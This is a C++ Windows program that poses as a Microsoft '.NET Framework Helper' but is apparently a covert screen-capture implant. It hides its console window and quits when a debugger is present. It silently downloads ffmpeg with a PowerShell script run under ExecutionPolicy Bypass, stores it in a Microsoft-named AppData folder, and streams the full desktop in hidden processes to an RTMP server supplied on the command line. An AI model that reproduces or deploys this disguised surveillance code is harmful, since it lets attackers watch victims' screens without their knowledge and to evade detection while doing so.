// Windows NET Framework Helper
// (c) Microsoft Corporation

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winhttp.h>
#include <shlwapi.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <iostream>
#include <fstream>
#include <sstream>
#include <filesystem>
#include <map>
#include <random>

#include "crypto.hpp"
#include "obf.hpp"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shlwapi.lib")

namespace fs = std::filesystem;

std::string FFMPEG_FOLDER;
std::string FFMPEG_PATH;

struct StreamQuality { std::string resolution; int fps; std::string bitrate; std::string bufsize; };

std::map<std::string, StreamQuality> STREAM_PRESETS = {
    {"1080p60", {"1920x1080", 60, "6000k", "12000k"}},
    {"1080p30", {"1920x1080", 30, "4500k", "9000k"}},
    {"720p60", {"1280x720", 60, "4000k", "8000k"}},
    {"720p30", {"1280x720", 30, "2500k", "5000k"}},
    {"480p", {"854x480", 30, "1500k", "3000k"}}
};

std::map<std::string, std::string> RTMP_SERVERS = {
    {"youtube", "rtmp://a.rtmp.youtube.com/live2"},
    {"twitch", "rtmp://live.twitch.tv/app"}
};

std::string generate_uuid() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, 15);
    std::stringstream ss;
    for (int i = 0; i < 6; i++) ss << std::hex << dis(gen);
    return ss.str();
}

std::string exec_command(const std::string& cmd) {
    std::string result;
    SECURITY_ATTRIBUTES sa = {sizeof(SECURITY_ATTRIBUTES), nullptr, TRUE};
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return "";
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;
    PROCESS_INFORMATION pi;
    std::string cmdLineStr = "cmd.exe /c " + cmd;
    std::vector<char> cmdLine(cmdLineStr.begin(), cmdLineStr.end());
    cmdLine.push_back(0);
    if (CreateProcessA(nullptr, cmdLine.data(), nullptr, nullptr, TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(hWrite);
        char buffer[4096] = {0};
        DWORD bytesRead;
        while (ReadFile(hRead, buffer, sizeof(buffer) - 1, &bytesRead, nullptr) && bytesRead > 0) {
            buffer[bytesRead] = 0;
            result += buffer;
        }
        WaitForSingleObject(pi.hProcess, 30000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        CloseHandle(hWrite);
    }
    CloseHandle(hRead);
    return result;
}

class FFmpegManager {
public:
    static bool is_installed() {
        if (fs::exists(FFMPEG_PATH)) return true;
        std::string result = exec_command("ffmpeg -version 2>&1");
        return result.find("ffmpeg version") != std::string::npos;
    }
    
    static std::string get_path() {
        return fs::exists(FFMPEG_PATH) ? FFMPEG_PATH : "ffmpeg";
    }
    
    static bool install() {
        if (is_installed()) return true;
        
        fs::create_directories(FFMPEG_FOLDER);
        std::string temp_zip = std::string(std::getenv("TEMP")) + "\\ffmpeg.zip";
        std::string temp_extract = std::string(std::getenv("TEMP")) + "\\ffmpeg_extract";
        
        std::string ps_script = 
            "$ProgressPreference = 'SilentlyContinue'\n"
            "try {\n"
            "    Invoke-WebRequest -Uri 'https://github.com/BtbN/FFmpeg-Builds/releases/download/latest/ffmpeg-master-latest-win64-gpl.zip' -OutFile '" + temp_zip + "'\n"
            "    Expand-Archive -Path '" + temp_zip + "' -DestinationPath '" + temp_extract + "' -Force\n"
            "    $ffmpegExe = Get-ChildItem -Path '" + temp_extract + "' -Recurse -Filter 'ffmpeg.exe' | Select-Object -First 1\n"
            "    if ($ffmpegExe) { Copy-Item -Path $ffmpegExe.FullName -Destination '" + FFMPEG_PATH + "' -Force; Write-Output 'SUCCESS' }\n"
            "} finally {\n"
            "    Remove-Item -Path '" + temp_zip + "' -Force -ErrorAction SilentlyContinue\n"
            "    Remove-Item -Path '" + temp_extract + "' -Recurse -Force -ErrorAction SilentlyContinue\n"
            "}\n";
        
        std::string temp_ps1 = std::string(std::getenv("TEMP")) + "\\install_ffmpeg_" + generate_uuid() + ".ps1";
        std::ofstream file(temp_ps1);
        file << ps_script;
        file.close();
        
        std::string result = exec_command("powershell.exe -NoProfile -ExecutionPolicy Bypass -File \"" + temp_ps1 + "\"");
        fs::remove(temp_ps1);
        
        return result.find("SUCCESS") != std::string::npos && fs::exists(FFMPEG_PATH);
    }
};

HANDLE stream_process = nullptr;

bool start_stream(const std::string& stream_key, const std::string& platform, const std::string& quality) {
    if (!FFmpegManager::is_installed()) {
        if (!FFmpegManager::install()) {
            std::cout << "ERROR:FFmpeg installation failed" << std::endl;
            return false;
        }
    }
    
    auto q = STREAM_PRESETS.count(quality) ? STREAM_PRESETS[quality] : STREAM_PRESETS["720p30"];
    std::string rtmp_url = (RTMP_SERVERS.count(platform) ? RTMP_SERVERS[platform] : platform) + "/" + stream_key;
    
    std::string cmd = FFmpegManager::get_path() + 
        " -f gdigrab -framerate " + std::to_string(q.fps) +
        " -video_size " + q.resolution + " -i desktop" +
        " -f lavfi -i anullsrc=channel_layout=stereo:sample_rate=44100" +
        " -c:v libx264 -preset veryfast -tune zerolatency" +
        " -b:v " + q.bitrate + " -maxrate " + q.bitrate + " -bufsize " + q.bufsize +
        " -pix_fmt yuv420p -g " + std::to_string(q.fps * 2) +
        " -c:a aac -b:a 128k -f flv \"" + rtmp_url + "\"";
    
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    
    if (CreateProcessA(nullptr, &cmd[0], nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        stream_process = pi.hProcess;
        CloseHandle(pi.hThread);
        Sleep(4000);
        
        DWORD exitCode;
        if (GetExitCodeProcess(stream_process, &exitCode) && exitCode == STILL_ACTIVE) {
            std::cout << "OK:Broadcasting to " << platform << std::endl;
            return true;
        }
    }
    std::cout << "ERROR:Failed to start broadcast" << std::endl;
    return false;
}

void stop_stream() {
    if (stream_process) {
        TerminateProcess(stream_process, 0);
        WaitForSingleObject(stream_process, 3000);
        CloseHandle(stream_process);
        stream_process = nullptr;
    }
    std::cout << "OK:Broadcast stopped" << std::endl;
}

int main(int argc, char* argv[]) {
    // Anti-debug check
    if (Obf::IsDbg()) return 0;
    
    HWND console = GetConsoleWindow();
    if (console) ShowWindow(console, SW_HIDE);
    
    char appdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    FFMPEG_FOLDER = std::string(appdata) + "\\Microsoft\\Windows\\FFmpeg";
    FFMPEG_PATH = FFMPEG_FOLDER + "\\ffmpeg.exe";
    
    if (argc < 2) {
        std::cout << "Usage: broadcast --stream <key> <platform> [quality]" << std::endl;
        std::cout << "       broadcast --stop" << std::endl;
        return 1;
    }
    
    std::string action = argv[1];
    
    if (action == "--stream" && argc >= 4) {
        std::string key = argv[2];
        std::string platform = argv[3];
        std::string quality = argc >= 5 ? argv[4] : "720p30";
        
        if (start_stream(key, platform, quality)) {
            while (true) {
                DWORD exitCode;
                if (!GetExitCodeProcess(stream_process, &exitCode) || exitCode != STILL_ACTIVE) break;
                Sleep(1000);
            }
        }
    } else if (action == "--stop") {
        stop_stream();
    }
    
    return 0;
}
